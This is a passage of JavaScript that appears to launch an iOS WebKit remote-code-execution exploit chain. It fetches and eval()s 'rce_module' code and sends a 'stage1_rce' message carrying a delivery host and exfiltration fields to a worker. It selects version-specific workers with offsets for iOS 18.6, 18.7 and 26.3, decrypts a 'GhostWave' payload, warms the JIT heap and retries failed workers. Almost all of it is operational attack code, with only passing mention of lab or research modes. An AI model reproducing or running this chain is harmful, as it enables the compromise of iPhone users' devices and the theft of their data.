                    worker.postMessage({ type: 'slow_fcall_done' });
                    break;
                default:
                    break;
            }
        }
        worker.onerror = function (err) {
            print('worker onerror: ' + workerFile + ' ' + (err && err.message ? err.message : err), true);
            try { worker.terminate(); } catch (e) {}
            finish(false);
        };
        worker.onmessage = message_handler;
        try {
            const mod = moduleForWorker(workerFile);
            let rceCode = mod ? getJS(mod + '?' + Date.now()) : '';
            // GitHub ships rce_module_18.6.js as an 85B stub — worker_18.6 is self-contained.
            // Do NOT fail the whole chain / fall through to 18.7 (wrong offsets → scribble crash).
            if (mod && (!rceCode || rceCode.length < 500)) {
                print('module stub/missing: ' + mod + ' (len=' + ((rceCode && rceCode.length) || 0) + ') — continuing with worker', true);
                if (!isIos186Plus(ios_version)) {
                    // Pre-18.6 still needs a real module
                    const fb = getJS('rce_module.js?' + Date.now());
                    if (fb && fb.length >= 500) {
                        rceCode = fb;
                        print('module fallback -> rce_module.js');
                    } else {
                        print('module load failed: ' + mod, true);
                        finish(false);
                        return;
                    }
                } else {
                    rceCode = '';
                }
            }
            if (rceCode) {
                try {
                    if (globalThis.__DSW_MODULE_DONE__) throw new Error('module already evaluated');
                    eval(rceCode);
                    globalThis.__DSW_MODULE_DONE__ = true;
                } catch (e) {
                    print('module eval error: ' + mod + ' ' + e, true);
                    if (!isIos186Plus(ios_version)) {
                        finish(false);
                        return;
                    }
                }
            }
            try { globalThis.ios_version_key = iosVersionKey(ios_version); } catch (e) {}
            const desiredHost = resolveDeliveryHost();
            if (!desiredHost) { print('fatal: no delivery host', true); finish(false); return; }
            if (isIos186Plus(ios_version)) {
                worker.postMessage(Object.assign({
                    type: 'stage1_rce',
                    desiredHost,
                    randomValues,
                    SERVER_LOG,
                    // En iPhone se desactiva GC; si el entorno pide __DSW_GC_DISABLE__=false
                    // (WebKit de escritorio) se salta para no corromper el heap.
                    noGc: (typeof window !== 'undefined' && window.__DSW_GC_DISABLE__ === false),
                    // En laboratorio (page) el worker salta la escritura iOS de GC.
                    lab: (typeof window !== 'undefined' && (window.__DSW_LAB__ === true || window.__DSW_GC_DISABLE__ === false))
                }, exfilFields()));
            } else {
                var attempt = new check_attempt();
                function onAttemptDone(result) {
                    if (!result) {
                        finish(false);
                        return;
                    }
                    if (!validateStage1Handoff()) {
                        finish(false);
                        return;
                    }
                    if (!postStage1ToWorker(worker, begin, origin, desiredHost)) {
                        finish(false);
                    }
                }
                attempt.start().then((result) => {
                    if (!result) {
                        attempt.start().then(onAttemptDone).catch(function (e) {
                            print('check_attempt retry failed: ' + e, true);
                            finish(false);
                        });
                    } else {
                        onAttemptDone(true);
                    }
                }).catch(function (e) {
                    print('check_attempt failed: ' + e, true);
                    finish(false);
                });
            }
        } catch (e) {
            finish(false);
        }
    });
}

async function launchExploitChain() {
    var grade = chain_target.usable_grade || '';
    print('usable_grade=' + (grade || '?') + ' weaponized=' + !!chain_target.weaponized);

    // DEAD / fully patched: still run research harness (26.3), do not claim exploit success
    if (chain_target.chain === 'ghostwave' && (grade === 'DEAD' || chain_target.patched)) {
        print('GhostWave DEAD path — research harness only: ' + chain_target.reason);
        if (chain_target.warning) print('warning: ' + chain_target.warning, true);
        const host = resolveDeliveryHost();
        if (!host) {
            print('fatal: no delivery host resolved', true);
            return;
        }
        var harnessChain = worker_plan.length ? worker_plan : ['rce_worker_26.3.js'];
        // Prefer 26.3 harness first
        if (harnessChain.indexOf('rce_worker_26.3.js') < 0) {
            harnessChain = ['rce_worker_26.3.js'].concat(harnessChain);
        }
        for (var hi = 0; hi < harnessChain.length; hi++) {
            var hc = harnessChain[hi];
            if (hc.indexOf('26.3') < 0 && grade === 'DEAD' && ios_version && ios_version[0] === 26 && (ios_version[1] || 0) >= 3) {
                continue; // do not burn long RCE workers on fully patched 26.3
            }
            var code = await resolveWorkerCode(hc);
            if (!code || code.length < workerMinBytes(hc)) {
                print('worker ' + hc + ' unavailable (' + (code ? code.length : 0) + ' bytes)');
                continue;
            }
            print('launch harness: ' + hc + ' @ ' + host);
            await runWorkerAttempt(code, hc);
            return;
        }
        print('fatal: 26.3 harness unavailable', true);
        return;
    }

    if (chain_target.patched && chain_target.chain !== 'ghostwave') {
        print('fatal: iOS version ' + chain_target.version_str + ' is patched: ' + chain_target.reason, true);
        if (chain_target.warning) {
            print('warning: ' + chain_target.warning, true);
        }
        return;
    }
    
    if (!chain_target.delivery_ok) {
        print('fatal: delivery blocked ? ' + chain_target.reason, true);
        return;
    }
    const host = resolveDeliveryHost();
    if (!host) {
        print('fatal: no delivery host resolved', true);
        return;
    }
    // JIT + heap warmup before worker spawn (short — long warmup delays S1)
    try {
        const warm = new Array(32);
        for (let w = 0; w < 3; w++) {
            for (let i = 0; i < warm.length; i++) warm[i] = { a: w, b: i, c: Math.random() };
            warm.sort((a, b) => a.b - b.b);
        }
        print('jit_warmup ok');
    } catch (e) {}
    const chain = worker_plan.length ? worker_plan : workerFallbackChain(ios_version);
    print('launch chain: ' + chain.join(' ? ') + ' @ ' + host
        + (chain_target.ghostwave ? ' [GhostWave]' : '')
        + (grade ? ' grade=' + grade : ''));
    if (chain_target.ghostwave) {
        await ensureGhostWaveDecrypt();
    }
    for (let wi = 0; wi < chain.length; wi++) {
        const candidate = chain[wi];
        const code = await resolveWorkerCode(candidate);
        if (!code || code.length < workerMinBytes(candidate)) {
            print('worker ' + candidate + ' unavailable (' + (code ? code.length : 0) + ' bytes)');
            continue;
        }
        if (wi > 0) print('worker fallback -> ' + candidate);
        const ok = await runWorkerAttempt(code, candidate);
        if (ok) return;
        // Un worker con exp() que falla deja el heap tocado: antes de saltar a
        // otro worker (offsets de otra iOS), reintentar el mismo en una instancia
        // NUEVA (heap y random limpios). Esto evita el fallo de cadena 18.6 -> 18.7.
        const retrySame = /18\.6/.test(candidate) && !/18\.7/.test(candidate);
        if (retrySame) {
            print('fresh retry same worker: ' + candidate, true);
            const ok2 = await runWorkerAttempt(code, candidate);
            if (ok2) return;
        }
        if (wi + 1 < chain.length) {
            print('retrying with ' + chain[wi + 1], true);
        }
    }
    print('fatal: all workers exhausted for iOS ' + (ios_version ? ios_version.join('.') : '?'), true);
}
launchExploitChain();
